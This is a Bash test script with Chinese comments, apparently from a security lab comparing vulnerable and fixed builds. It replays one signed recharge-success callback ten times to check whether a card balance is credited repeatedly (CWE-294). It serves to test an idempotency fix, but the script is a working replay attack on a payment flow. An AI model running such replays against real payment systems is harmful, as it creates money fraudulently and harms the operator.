#!/usr/bin/env bash
# V3 重放（CWE-294）
# 攻击思路：抓一条充值成功回调，原样重放 10 次。
# 判据：vuln 每次都入账（余额 +10 笔）；fixed 第 2 次起返回 DUPLICATE 且余额不变。
set -u
cd "$(dirname "$0")" || exit 1
. ./lib.sh

REPLAY="${REPLAY:-10}"

echo "== V3 回调重放（${REPLAY} 次）=="
hr
login >/dev/null
CARD=$(ensure_card)
echo "卡号       : $CARD"

BEFORE=$(balance_of "$CARD")
echo "攻击前余额 : $(yuan "$BEFORE") 元"

ORDER=$(curl -s -X POST "$BASE/api/recharge/orders" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d "{\"cardNo\":\"$CARD\",\"amountCent\":10000,\"channelCode\":\"WECHAT\"}")
RNO=$(echo "$ORDER" | json_get rechargeNo)
TXN="REPLAY-$RANDOM"
echo "订单号     : $RNO（100.00 元）"
echo "渠道流水号 : $TXN（同一条，重复使用）"
hr

PAYLOAD="{\"rechargeNo\":\"$RNO\",\"channelTxnNo\":\"$TXN\",\"amountCent\":10000,\"status\":\"SUCCESS\",\"channelCode\":\"WECHAT\"}"
OK=0
DUP=0
for i in $(seq 1 "$REPLAY"); do
  # 每次重新签名（nonce 不同），模拟"攻击者拿到合法报文后重发"
  SIGN=$(sign_header_channel "WECHAT" "$RNO" "$TXN" 10000 "SUCCESS")
  R=$(curl -s -X POST "$BASE/api/channel/notify/recharge" \
    -H "Content-Type: application/json" -H "X-Channel-Sign: $SIGN" \
    -d "$PAYLOAD")
  if echo "$R" | grep -q '"result":"SUCCESS"'; then
    OK=$((OK + 1))
    echo "  第 $i 次：入账成功"
  elif echo "$R" | grep -q 'DUPLICATE'; then
    DUP=$((DUP + 1))
    echo "  第 $i 次：被幂等拦截（DUPLICATE）"
  else
    echo "  第 $i 次：$R"
  fi
done

AFTER=$(balance_of "$CARD")
hr
echo "成功入账次数 : $OK / $REPLAY"
echo "被拦截次数   : $DUP"
echo "攻击前余额   : $(yuan "$BEFORE") 元"
echo "攻击后余额   : $(yuan "$AFTER") 元"
echo "余额变化     : $(yuan $((AFTER - BEFORE))) 元（一单 100 元，理论应为 $(yuan $((OK * 10000))) 元）"
if [ "$OK" -gt 1 ]; then
  echo ">>> 结论：漏洞存在。一条回调被重放 $OK 次，凭空多出 $(yuan $(((OK - 1) * 10000))) 元。"
else
  echo ">>> 结论：已修复。同一 channelTxnNo 只入账一次。"
fi